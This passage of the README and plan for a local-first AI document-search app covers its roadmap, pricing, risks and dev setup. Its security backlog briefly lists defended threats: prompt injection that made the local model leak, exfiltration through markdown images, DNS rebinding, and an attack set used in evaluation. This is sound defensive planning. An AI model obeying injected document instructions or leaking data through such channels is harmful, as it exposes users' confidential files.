    - ✅ **Webview hardening:** CSP = core CSP (tested); `freezePrototype`; **each command allowed by name**, no plugin permissions for JS (tested); navigation locked to the bundled UI (tested); answer HTML rebuilt from an allowlist; ids, never paths, from the webview; "Open" only for indexed document types (tested)
    - 📝 UI is plain HTML/CSS/JS with **0 npm dependencies** and no build step (instead of React; ADR-0015 §3)
    - ⚠️ Search waits while a big folder is being *parsed* (P23); app and CLI can't share the data folder at the same time (X26); no automated UI test yet
- **Week 10:** Privacy dashboard + ledger + **Offline mode**; disk-encryption check; hardware tier detection; model downloader with hash check; signed installer & updater
  - **Status (2026-11-28):** see [ADR-0016](docs/adr/0016-privacy-offline-models-installer.md)
    - ✅ **Offline mode** enforced inside the egress gateway, read from the encrypted DB at send time, refused before ledger or socket (tested at gateway and core level); UI badge, Cloud AI/downloads/updates disabled
    - ✅ **Privacy & models tab:** Offline switch, data/model locations, what is encrypted, **disk encryption** (BitLocker/Device Encryption, no admin), hardware tier, models, NVIDIA key (save/remove), updates, and the **privacy ledger** (downloads and update checks included, one row per network hop)
    - ✅ **Hardware tiers** (`system.rs`): dedicated VRAM from the registry, RAM, CPU → Lite / Standard / Pro with plain advice. Dev laptop: RTX 3050 4 GB → **Standard**, BitLocker **on**
    - ✅ **Model downloader** through the gateway: redirects re-checked against the allowlist at every hop (`huggingface.co`, `*.hf.co`), **resumable** (HTTP Range), size-capped, **SHA-256 verified** before keeping; models in `%LOCALAPPDATA%\Kairo\models`; the running app reloads them. e5-small (135 MB, resumed from 50 MB): 2.3 s, verified
    - ✅ **Signed updates** in Tauri's format, fetched through the gateway and verified with minisign in Rust (valid / tampered / wrong-key tests); key + URL compiled in, off otherwise. Checked end to end: a real installer's `.sig` verifies and a 1-byte-tampered copy is rejected
    - ✅ **Installer** (`scripts/build-installer.ps1`): NSIS per-user (no admin), SQLCipher release, parse worker + hash-checked `pdfium.dll` + local AI engine bundled: **14 MB** (budget < 50 MB)
    - 🐛 Fixed: the app showed "could not open its data folder" at launch while the embedding model warmed up
    - ⚠️ Installer not Authenticode-signed until a certificate exists (X34, manual step 7); update-signing key is a manual step (26); no CI installer job yet (P26)
- **Exit:** a non-technical tester installs, indexes 5k files, gets instant results and cited answers. Recall@10 ≥ 85%, faithfulness ≥ 90%, **attack set: 0 failures**, perf budgets met
- **Automated evaluation (2026-11-30):** 5,000-file retrieval Recall@10 87.6%; multilingual Recall@10 100%; faithfulness 94%; 0 failures or leaks across 13 attack questions. After follow-up tuning, answer-retrieval p95 was 2.06 s and model memory was 422 MB idle / 1.02 GB while answering, within the revised CPU budgets in §19. Manual review scored Phase 1 question types 21/22 (95%); numeric and multi-hop gaps remain scheduled for Phases 3–4. The detailed report is local and git-ignored at `eval/reports/phase1-exit.md`.
- **Manual exit checks remain:** non-technical tester install/use, hotkey and tray behavior, warm local answer performance on Vulkan, and index-size measurement on real documents. Phase 2 starts with the external security review before beta onboarding (manual step 17).

### Phase 2: Private Beta (Weeks 11–14)
- **Week 11:** **External security review**; fix findings
- **Week 12:** Onboard 15–25 beta users (lawyers, CAs, consultants); in-app feedback (👍/👎 + "what was wrong")
- **Week 13–14:** Fix top issues; performance pass on real machines; landing page + waitlist
- **Exit:** ≥ 40% weekly active in beta week 4; ≥ 10 users say they'd pay

### Phase 3: Trust & Reach (Weeks 15–19)
- Conflict detection, "as of" dates, confidence labels, high-stakes mode
- Numeric pipeline (Indian formats); correction memory; workspaces with per-workspace privacy
- OCR; email (local mbox/PST first, then Gmail OAuth)
- History retention controls (index encryption moved into the MVP after SP-6)
- Accessibility pass (keyboard, screen reader, contrast)
- **Exit:** v1 quality targets on real + synthetic sets

### Phase 4: Knowledge Graph & MCP (Weeks 20–25)
- L0 structural graph → L1 entities → name matching + merge UI
- Router multi-hop & temporal strategies; `SUPERSEDES` detection; graph view
- L2 background extraction (strict JSON schema) for important docs
- **MCP server** with consent prompts, scopes, rate limits, bulk-dump detection, audit
- **Exit:** multi-hop +20 points vs no-graph; MCP passes attack-set tests

### Phase 5: Paid Launch v1.0 (Weeks 26–31)
- macOS build (sandbox, notarization, parallel-walk discovery)
- Kairo Cloud Proxy, accounts, Stripe/Razorpay, abuse detection
- Pen test; docs site; onboarding tour
- Launch: Product Hunt, Show HN, LinkedIn, YouTube demos, legal/CA communities
- **Exit:** 1,000 installs, 100 paying users

### Phase 6: Teams & Enterprise (Months 8–14)
- Kairo Server (Docker/Helm), shared workspaces, fail-closed permission-aware search
- Connectors: Google Drive, SharePoint/OneDrive, Slack, Notion, Confluence
- Admin console, SSO/SCIM, audit log, MSI + Group Policy/Intune
- Corrections review workflow; NVIDIA NIM on-prem guide
- SOC 2 Type I; first 3–5 enterprise pilots; bug bounty
- **Exit:** ₹1 Cr / $120k ARR run-rate

---

## 23. Business Model & Pricing

| Plan | Price | For | Includes |
|---|---|---|---|
| **Starter** | ₹0 / $0 | Free search | About 400 pages of text a month (300k tokens), document and source-code search by words or meaning, viewer |
| **Plus** | ₹499/mo / $8/mo | Daily work | About 1,600 pages a month (1.2M tokens), better answer ranking, cited and checked answers with your own cloud key |
| **Pro** | ₹799/mo / $12/mo (yearly ~20% off) | Professionals, fully offline | About 4,000 pages a month (3M tokens), answers written on this computer, every advanced feature as it ships (email, OCR, graph, MCP server, high-stakes mode) |
| **Teams** | ₹1,499 / $20 per user/mo | Firms of 5–100 | Shared workspaces, Kairo Server, admin, connectors |
| **Enterprise** | Custom (from ~$25k/yr) | 100+ employees, regulated | On-prem GPU, SSO/SCIM, audit, MSI/GPO, SLA, compliance support |

**Plans in the app (`new_feature.md`, ADR-0020, ADR-0023):** the licence key carries the plan, its features and the monthly limit under its signature (key version 3, in tokens of text; version-2 keys convert 1 file to 6,000 tokens; `crates/kairo-core/src/plan.rs`). People see a coloured bar and "XX% of this month's limit" (green to 35%, yellow-orange to 80%, dark orange to 90%, red to 100%) and limits as pages; the word "tokens" never appears.
- Every first-time user can opt into a local seven-day trial with all current desktop features. It needs no account or payment details and falls back to Starter; language search is included on every plan. The encrypted local start date is not server-bound and can be reset by deleting app data.
- **What counts:** the text Kairo reads, once. A new file costs its text in the month it's first read; an edit costs only growth; a different document saved over a searched file counts as new. Name-only, failed and no-text files are free.
- **Near the limit:** below 90%, newest files first; from 90%, smallest first, and one file may take usage past 100% (to at most 110%).
- **At the limit:** search, answers and the viewer keep working. Add folder is refused. New files wait, searchable by name; changed files keep the version Kairo read, until the month resets.
- **Removal:** always allowed. Unsearched files give their text back; searched ones keep counting. Beta keys get Pro.

**Local currencies:** the website shows prices in the visitor's currency (detected on their own device from the time zone, then the browser language; no IP lookup). Each currency has a set price point, not a live conversion; the table lives in `apps/web/main.js` (`PRICES`). Countries without a set price see US dollars. There is no currency switch: the price always follows the visitor's location.

**Unit economics (Pro, rough):** most work runs locally → near-zero inference cost; cloud credits capped at ≤ 25% of plan revenue with local fallback; target gross margin ≥ 80%.

**Other revenue (later):** industry packs, Kairo Engine SDK licensing for OEMs/ISVs, NVIDIA RTX "AI PC" partnerships.

---

## 24. Go-To-Market

### Positioning
"**The private AI for professionals who can't use ChatGPT on client data.**"

### Phase 1: Niche wedge (first 100 paying users)
- One niche first: **lawyers + chartered accountants in India**, then US/EU solo practitioners
- Direct outreach on LinkedIn; demos at bar associations, CA study circles, ICAI events
- Content: "I searched 4,000 contracts in 3 seconds, with Wi-Fi off" (short videos showing **Offline mode**)
- Founder-led onboarding calls
- **Security whitepaper** + public threat model, which wins trust with cautious buyers

### Phase 2: Product-led growth
- Free tier + shareable cited answers (with Kairo watermark)
- SEO: "Private ChatGPT alternative for lawyers", guides, comparisons
- Developer community via MCP server (MCP directories, GitHub)
- Launches: Product Hunt, Show HN, r/LocalLLaMA, r/selfhosted, r/LawFirm

### Phase 3: Enterprise
- Pro users inside companies → Teams pilots (bottom-up)
- IT resellers & system integrators in India; NVIDIA Inception program
- ROI case studies ("saves 6 hrs/week per associate")

---

## 25. Competitive Landscape

| Product | What they do | Gap Kairo fills |
|---|---|---|
| ChatGPT / Claude / Gemini (projects, uploads) | Cloud chat with uploaded files | Not private/offline; manual uploads; no persistent graph |
| Microsoft 365 Copilot | AI across M365 data | Cloud, expensive, Microsoft-only |
| OS-level AI search (Windows / macOS features) | Built-in semantic file search | Single-platform, basic answers, no citations/graph/trust pipeline, no MCP control |
| Glean | Enterprise search + AI | Enterprise-only, cloud, expensive |
| Notion AI / Mem | AI inside their own app | Only their own content |
| NVIDIA ChatRTX | Local chat over files on RTX PCs | Demo-grade; RTX-only; no graph, security model or connectors |
| AnythingLLM / Khoj / open-source RAG | Self-hosted chat-with-docs | Technical setup; basic retrieval; no polish, graph or security architecture |
| GraphRAG / LightRAG (libraries) | Graph RAG research code | Libraries, not products; expensive indexing |

**Kairo's position:** consumer-grade speed and polish + enterprise-grade security + local-first privacy + graph intelligence.

---

## 26. Metrics That Matter

| Category | Metric |
|---|---|
| Activation | % installs with first instant result in < 2 min; ≥ 3 questions on day 1 |
| Engagement | Weekly active users; searches and answers per user per week |
| Quality | 👍 rate; wrong-answer reports per 100 answers; abstention rate |
| Speed | p95 instant-result latency and first-token latency on real user machines |
| Trust | % users enabling cloud modes; MCP grants revoked; security reports |
| Retention | Week-4 and month-3 retention |
| Revenue | Free → Pro conversion (3–5%); MRR; churn (< 3%/mo) |
| Reliability | Crash-free sessions (> 99.5%); indexing failures per 1k files |

Weekly usage counts are **opt-in**; a licence key's activation is reported once. Nothing ever includes content (ADR-0022). Use `cargo run -p kairo-license -- admin` to open the local interactive key manager (optional `--dir PATH --db FILE` overrides); `cargo run -p kairo-license -- dashboard` still exports the read-only HTML report. Plan or expiry changes issue a replacement key. Resetting usage starts a new monthly allowance period when that key is activated, while weekly usage history stays in the ledger. Because app verification is offline, an old key can remain usable until its expiry or a later app release ships its revocation list.

---

## 27. Risks & Mitigations

| Risk | Impact | Mitigation |
|---|---|---|
| OS vendors ship built-in AI search | High | Cross-platform, cross-app, trust features, regulated niches, MCP control, enterprise |
| Rust core slows early development | Medium | Use proven crates; keep optional Python worker for experiments; strict MVP scope |
| Local models too weak on low-end PCs | Medium | Instant lane works without AI; hybrid cloud; hardware tiers |
| Graph extraction slow or expensive | Medium | Layered graph; L2 only for important docs; lazy L3 |
| Name matching errors | Medium | Conservative thresholds, user confirmation, reversible merges |
| NVIDIA free API limits / terms change | Medium | Model-agnostic router; multiple providers; local-first |
| Prompt injection / data theft | High | Structural defenses (§14), attack set in CI, external review |
| A security incident destroys trust | **Critical** | Security-first architecture, reviews before beta, bug bounty, incident plan, transparent disclosure |
| Sandboxing differs per OS, gaps on some | Medium | Per-OS sandbox crate with tests; Windows first; document limits honestly |
| Large model downloads hurt onboarding | Medium | Instant search works before any model download; resumable downloads; Lite tier with cloud |
| Users don't trust a new brand | High | Offline mode demo, open threat model, optional open-source engine core, third-party audit |
| Solo founder bandwidth | High | Small MVP; hire per §28; eval set prevents wasted work |

---

## 28. Team & Hiring Plan

| Stage | Roles |
|---|---|
| **Now (0–6 months)** | Founder (product + engine) + 1 Rust/desktop engineer; **contract security reviewer before beta** |
| **Post-beta (6–12 months)** | ML/retrieval engineer, designer, founding customer success (legal/finance background) |
| **Enterprise (12–24 months)** | Security engineer (full-time), DevOps, 2 enterprise AEs, solutions engineer, support |

**Advisors to find:** a senior lawyer/CA, an enterprise security expert, an AI-infrastructure person (NVIDIA ecosystem).

**Funding path:** bootstrap to beta → NVIDIA Inception + startup credits → pre-seed after ~100 paying users.

---

## 29. Legal & Licensing Checklist

- [ ] Trademark search & filing for "Kairo" (India Class 9 & 42; USPTO; EUIPO)
- [ ] Company incorporation (Pvt Ltd in India, or Delaware C-Corp if raising from US investors)
- [ ] Review **NVIDIA API Catalog terms** (trial vs production)
- [ ] Licenses of every model (Llama Community License, NVIDIA Open Model License, Apache-2.0, etc.) → `THIRD_PARTY_LICENSES.md`
- [ ] Licenses of every library (pdfium BSD-style, Tantivy MIT, chacha20poly1305 MIT/Apache-2.0, SQLCipher community BSD-style; avoid AGPL in closed parts)
- [ ] Privacy policy, terms of service, DPA (Teams/Enterprise)
- [ ] India DPDP Act & GDPR review
- [ ] Code-signing certificates (Windows, Apple Developer ID)
- [ ] `SECURITY.md` + responsible disclosure policy
- [ ] Open-source strategy: e.g. open **Kairo Engine** core (Apache-2.0) for trust; closed desktop/enterprise features

---

## 30. Known Gaps & Improvement Backlog

Findings from the architecture review. **P0 = must fix before beta · P1 = before paid launch · P2 = later.**

### 30.1 Speed
| # | Gap | Improvement | Priority |
|---|---|---|---|
| S1 | Python sidecar would bloat installer and slow startup | Rust core; Python optional and off the hot path | P0 |
| S2 | Every question waits for AI | Two-lane query: instant results first | P0 |
| S3 | Local model cold start 5–15 s | Warm-up on hotkey, keep-alive, prompt caching | P0 |
| S4 | Hours before first useful search | Parallel-walk bootstrap for file names (Windows Search index rejected in SP-4) | P0 |
| S5 | Indexing junk (node_modules, binaries) wastes hours | Default exclusion list | P0 |
| S6 | OneDrive/Dropbox placeholders trigger mass downloads (SP-7: even an open-for-read downloads; NO_RECALL flag ignored) | Attribute check from directory listing before any read-open; single guarded `open_for_read()`; opt-in throttled downloads | P0 |
| S14 | Dropbox, Google Drive, iCloud and OneDrive for Business placeholders not yet verified | Repeat SP-7 checks per provider before claiming support | P1 |
| S7 | LLM-based routing adds latency | Rules + embedding classifier | P1 |
| S8 | Verification doubles latency | Layered check (cheap first, model only on doubtful) | P1 |
| S9 | Repeated questions recomputed | Semantic cache with lineage-based invalidation | P1 |
| S10 | Indexing drains battery | Resource governor, pause on battery | P1 |
| S11 | Changing embedding model forces full rebuild | Versioned embeddings, dual-index migration | P2 |
| S12 | llama.cpp CUDA build needs several hundred MB of NVIDIA libraries, which breaks the installer target | ✅ SP-1: Vulkan default (+18 MB compressed vs CUDA 751 MB), 76–107% of CUDA speed; no CUDA in MVP | done |
| S16 | Vulkan on small-VRAM GPUs collapses with default settings (SP-1: 1,500-token prompt 419 t/s; 7B 4.9 t/s, slower than CPU) | VRAM-aware auto-config: flash attention on, ubatch 256 on ≤ 6 GB, layers from free VRAM minus ≥ 1 GB margin; one-time self-benchmark | P0 |
| S17 | Lite-tier machines (no discrete GPU) give slow local answers (3B: 12–28 s to first token) | Lead with instant search + cited passages; cloud or opt-in 1–1.5B model; test small models | P1 |
| S18 | SP-1 measured speed only, not answer quality | Eval 3B vs 7B vs cloud answers (correctness, faithfulness, citations) in Phase 1 | P1 |
| S13 | bge-m3 is not "small" (~570M params), too slow on laptop CPUs | ✅ SP-2: e5-small int8 chosen (92% R@1 multilingual, 8× faster than bge-m3) | done |
| S15 | Embedding is the slowest indexing step (33 chunks/s CPU; **9.7/s on 2 slow cores ≈ 3 h per 100k chunks**, SP-8) | Keyword-first indexing, priority queue, GPU (DirectML) when available, skip unchanged chunks; **static embeddings as a fast first pass (P1 after SP-8)**; honest "smart search % ready" UI | P1 |
| S19 | Thread pools sized from core count over-subscribe constrained machines (SP-8: 8 threads on 2 allowed cores, 1.8× slower) | ✅ `usable_cpus()` reads the process affinity mask; all pools must use it | P0 (walker fixed) |
| P13 | Hindi/Gujarati eval text written by Claude; set is small (60 questions) | Native-speaker review + real multilingual questions from volunteers | P1 |

### 30.2 Safety & privacy
| # | Gap | Improvement | Priority |
|---|---|---|---|
| X1 | Localhost HTTP API attackable by websites (DNS rebinding) | No TCP ports; IPC + pipes with user ACL | P0 |
| X2 | Markdown images can exfiltrate data | Sanitized renderer, no remote images, strict CSP | P0 |
| X3 | Parsers exposed to malicious files | Sandboxed parse workers + fuzzing | P0 |
| X4 | Secrets (.env, keys) indexed and repeated | Exclusions + secret scanner + masking | P0 |
| X5 | Any library could leak data to the network | Single egress gateway + ledger + Offline mode | P0 |
| X6 | Prompt injection relies on a detector | Structural defenses; dual-LLM action layer | P0 |
| X7 | Deleted files survive in summaries/caches/vectors | Lineage table + cascade + deletion test | P0 |
| X8 | Updates and models could be tampered with | Signed updates, hash-pinned models, no pickle | P0 |
| X9 | MCP allows bulk export of the knowledge base | Consent, scopes, rate limits, dump detection, audit | P1 |
| X10 | Tantivy/LanceDB not encrypted at rest | ✅ SP-6: encrypted Tantivy Directory (+6%), encrypted vector segments, DPAPI key; moved into MVP | P0 |
| X20 | SQLCipher (vendored OpenSSL) fails to build with Git's MSYS Perl | Native Perl (Strawberry) on dev machines + CI; fallback: column-level AEAD encryption | P1 |
| X21 | DPAPI key can be lost if an admin resets the Windows password | Index rebuildable from sources; encrypted backup of user facts with a user-held recovery key | P1 |
| X11 | Question history is sensitive | Encryption, retention limits, pause switch | P1 |
| X12 | Opening cited files could launch malware | Built-in viewer; never launch executables | P1 |
| X13 | Redaction can miss personal data | Honest UI; Private as default for sensitive workspaces | P1 |
| X14 | Team knowledge poisoning via corrections | Author-scoped corrections + review | P2 |
| X15 | Stale permissions in Teams leak documents | Freshness checks; fail closed | P2 |
| X17 | Low-integrity sandbox still allows reading user files and network access (found in SP-3) | AppContainer + Job Object for all parsers (ADR-0006) | P0 |
| X18 | AppContainer worker can write its private container temp (data could persist between files) | Wipe container `AC` folder on each worker start; core never reads it | P1 |
| X19 | Prebuilt PDFium binary is a supply-chain dependency | Pin sha256; track upstream security fixes; evaluate building PDFium in CI | P1 |
| X22 | calamine 0.30.1 panics/overflows on crafted XLSX (found by Kairo's fuzzer: cell-reference integer overflow, unchecked shared-string index) | `xlsx_guard` validates references, row/column limits, shared-string indexes and dense sheet area before calamine; report upstream; keep fuzzing | P0 (mitigated) |
| X23 | PDF parsing untested in CI (no pdfium.dll on runners) | CI step to download the pinned PDFium build and verify its sha256 | P1 |
| X24 | ML model files are an attack surface (ONNX Runtime parses them) | Pinned revision + SHA-256 in `config/models.json`, verified before every load (week 6) | P0 (done) |
| X25 | `ort-sys` downloads ONNX Runtime binaries at build time | Pinned version, hashes checked by ort-sys; evaluate building ONNX Runtime ourselves or vendoring the binary with our own hash before release | P1 |
| X26 | A process can't open the keyword index while another process commits (Windows can't replace memory-mapped files) | Daemon is the only writer and owns all indexes (ADR-0008); CLI tools talk to it once it exists | P1 |
| P14 | Vector search always returns nearest neighbours, so irrelevant results appear for questions with no answer | Abstention in the answer lane (week 7); consider a reranker-score floor for "no good match" | P1 |
| P15 | One-shot CLI start-up ~1 s (model load + hash), ~3.5 s with `--rerank` | Daemon keeps models loaded (ADR-0008); hash check once per file change | P1 |
| P16 | Hybrid RRF lowers MRR on cross-language questions (0.904 vector → 0.547) | Reranker fixes it (0.992); make rerank default in the answer lane; revisit fusion with real multilingual questions | P1 |
| P17 | Local answers on CPU take ~25 s (prompt ~70 tokens/s) | Vulkan build (step 21) on GPUs; Vulkan in CI before release; warm worker in the daemon | P0 |
| P18 | Sums over many documents ("total invoiced in FY 2024-25") are abstained by the model | Numeric questions: extract amounts with code (invoice fields) and add them in code, cite each invoice (README §11) | P1 |
| P19 | Multi-hop answers can follow the wrong document (q025) | Graph edges (onboarded-by → vendor → invoices) and a "check the chain" step (Phases 3–4) | P1 |
| P20 | Answer grading is automatic and lenient | Human spot checks + LLM-judge (cloud, opt-in) before publishing accuracy numbers | P1 |
| X27 | Egress gateway has no proxy support (corporate networks) | Honour system proxy via an allowlisted CONNECT; never bypass the allowlist | P2 |
| X28 | `llama-cpp-2` compiles a large C++ codebase into a worker that parses model files | Sandbox (no network, read-only model dir), pinned GGUF hashes, pinned crate version, fuzz the protocol; track llama.cpp security fixes | P1 |
| X29 | Local models obey or are confused by injected instructions (1 leak, 5 wrong abstentions without scrubbing) | `scrub.rs` before prompting (done); grow `attacks_v1` with every new attack class; Hindi/Gujarati attacks | P0 (mitigated) |
| X30 | Tier 1 can't judge meaning ("not renewed" vs "renewed") | Tier 2: cloud LLM judge (opt-in) for doubtful sentences; local LLM judge once on GPU | P1 |
| P21 | Cross-language answers are mostly "Unchecked" (names are transliterated) | Transliteration-aware name matching (Devanagari/Gujarati ↔ Latin) in tier 1 | P2 |
| P22 | Local model refuses sources whose file names look malicious | Consider passing neutral source labels (`[1]`, page) instead of file names to the model; keep names in the UI | P2 |
| P23 | Search waits while a large folder is being parsed (one core lock; parsing holds it for the whole pass) | Commit and yield every N files in `index_folder`, or a read-only search handle beside the writer (daemon, ADR-0008) | P1 |
| P24 | Answers appear only when complete (~25 s on CPU) | Stream sentences to the UI one by one *after* each passes tier 1 (ADR-0014 §5); GPU build (P17) | P1 |
| X31 | Webview is the largest new attack surface (shows untrusted document and model text) | CSP = core CSP, allowlist rebuild of answers, text nodes only, per-command permissions, navigation guard (ADR-0015); WebDriver UI tests with the attack set (week 10) | P0 (mitigated) |
| X36 | Licence keys are checked offline: revocation waits for the next release, keys aren't machine-bound, a patched binary skips the check (ADR-0019) | Expiry on beta keys; revocation list in each release; optional opt-in online check and machine binding with paid plans | P2 |
| X34 | Installers are not Authenticode-signed until a certificate exists (SmartScreen warns testers) | Manual step 7 (certificate) → `KAIRO_SIGN_THUMBPRINT` in `build-installer.ps1`; consider Azure Trusted Signing | P1 |
| X35 | Update-signing private key compromise would let an attacker ship "valid" updates | Key generated and kept offline by the founder (never in the repo or CI logs), password-protected; rotate by shipping a new pubkey in a signed update; consider a second signature (Authenticode) check before running the installer | P1 |
| P25 | Hardware detection shells out to PowerShell (~1 s); blocked by some company policies | Native DXGI adapter query + `GetPhysicallyInstalledSystemMemory` in a small unsafe-isolated crate | P2 |
| P26 | No CI job builds the installer yet (needs the pinned pdfium.dll as a CI artefact) | Fetch pdfium-binaries by URL + hash in CI, build `-NoSqlcipher` installer on each tag, attach to the release | P1 |
| X32 | Tauri 2.13 needs gtk 0.19, which tauri-plugin-dialog 2.8 doesn't support: we pin Tauri 2.12 | Move Tauri, tauri-build and the dialog plugin together when the plugin catches up; track Tauri security releases | P2 |
| X33 | ~~`cargo deny` reported 10 advisories in parsing/storage dependencies (`zip` 2.6/4.6, `quick-xml` 0.37, `calamine` 0.30, bundled SQLite)~~ **Done 2026-11-28:** upgraded to `zip` 9.9, `quick-xml` 0.42, `calamine` 0.38, `rusqlite` 0.43 (SQLite fix); entity references now resolved explicitly (only the 5 predefined + char refs, tested); `cargo deny check` fully green; SQLCipher build and mutation fuzzing pass | Keep `cargo deny` in CI; upgrade parser crates promptly when advisories land | ✅ |
| X16 | Data folder inherits `%LOCALAPPDATA%` permissions, which third-party software can widen (found in SP-5) | Protected DACL on data dir (user + SYSTEM) before writing anything | P0 |

### 30.3 Product & reach
| # | Gap | Improvement | Priority |
|---|---|---|---|
| P1 | MVP too large for one person | Cut graph, email, MCP, macOS from MVP | P0 |
| P2 | Synthetic eval overstates quality | Real questions from professionals in Week 1 | P0 |
| P3 | Citations open external apps; no passage highlight | Built-in viewer with highlight | P0 |
| P4 | English-only would miss Indian market | Multilingual embeddings from day one | P0 |
| P5 | Indian number/date formats break numeric answers | Lakh/crore, dd/mm, FY Apr–Mar parsing | P1 |
| P6 | Users can't see why files were skipped | Skip reasons in UI | P1 |
| P7 | No accessibility plan | Keyboard, screen reader, contrast | P1 |
| P8 | Big model downloads hurt onboarding | Instant search before models; resumable downloads | P1 |
| P9 | IT departments can't deploy at scale | MSI + Group Policy/Intune settings | P2 |
| P10 | User corrections lost if index is rebuilt | Separate encrypted backup of facts | P2 |
| P11 | No multi-device story | End-to-end encrypted sync between own devices | P2 |
| P12 | Corrupt index has no recovery path | Integrity checks, partial rebuild, safe mode | P1 |

---

## 31. Open Questions

1. Open-source the engine core from day one (trust + community) or after v1?
2. First niche: legal or finance (CA)? → decide after 15 customer interviews
3. MCP Rust SDK mature enough, or use the TypeScript SDK for `kairo-mcp`?
4. India-first pricing vs global-first pricing at launch?
5. Should the free tier include limited cloud credits (higher conversion, higher cost)?
6. ~~Tantivy encrypted `Directory` in-house, or an encrypted container?~~ **Decided (SP-6, ADR-0009): in-house encrypted Directory (+6% overhead).**
7. Is Windows AppContainer practical for parse workers, or are low-integrity process + Job Object enough for v1?

---

## 32. Getting Started (Development)

> The code doesn't exist yet. This section describes the intended setup.

### Prerequisites
- Rust (stable) + Tauri 2 prerequisites (WebView2 on Windows)
- (Optional) Python 3.12+ and [`uv`](https://github.com/astral-sh/uv) for `ml/` and evaluation tooling
- (Optional) NVIDIA API key from [build.nvidia.com](https://build.nvidia.com)

### Core engine (CLI for development)
```bash
cargo build --workspace
cargo run -p kairo-core -- index ./sample-docs
cargo run -p kairo-core -- search "notice period acme"        # instant lane
cargo run -p kairo-core -- ask "What is the notice period in the Acme contract?"
```

### Desktop app
```bash
cargo run -p kairo-app            # no Node/pnpm needed: the UI is plain HTML/CSS/JS (ADR-0015)
```
Set `KAIRO_DATA_DIR` to try it on a separate index (default: the CLI's data folder).

### Quality, security & performance checks
```bash
cargo test --workspace
cargo audit && cargo deny check
cargo fuzz run parse_pdf            # in fuzz/
cargo bench -p kairo-query          # performance budgets
uv run eval/harness/run_eval.py --dataset eval/datasets/synthetic_v1 --report eval/reports/latest.md
```

### Configuration (`%LOCALAPPDATA%\Kairo\config.toml`, created on first run)
```toml
privacy_level = "private"     # private | balanced | power
offline_mode  = false
history_retention_days = 90

[models]
local_llm  = "nemotron-nano-q4"
embeddings = "multilingual-small-int8"
```
API keys are stored in the OS keychain, **never** in config files or environment files committed to git.

---

<p align="center"><b>Kairo</b>: The right answer, right when you need it.</p>
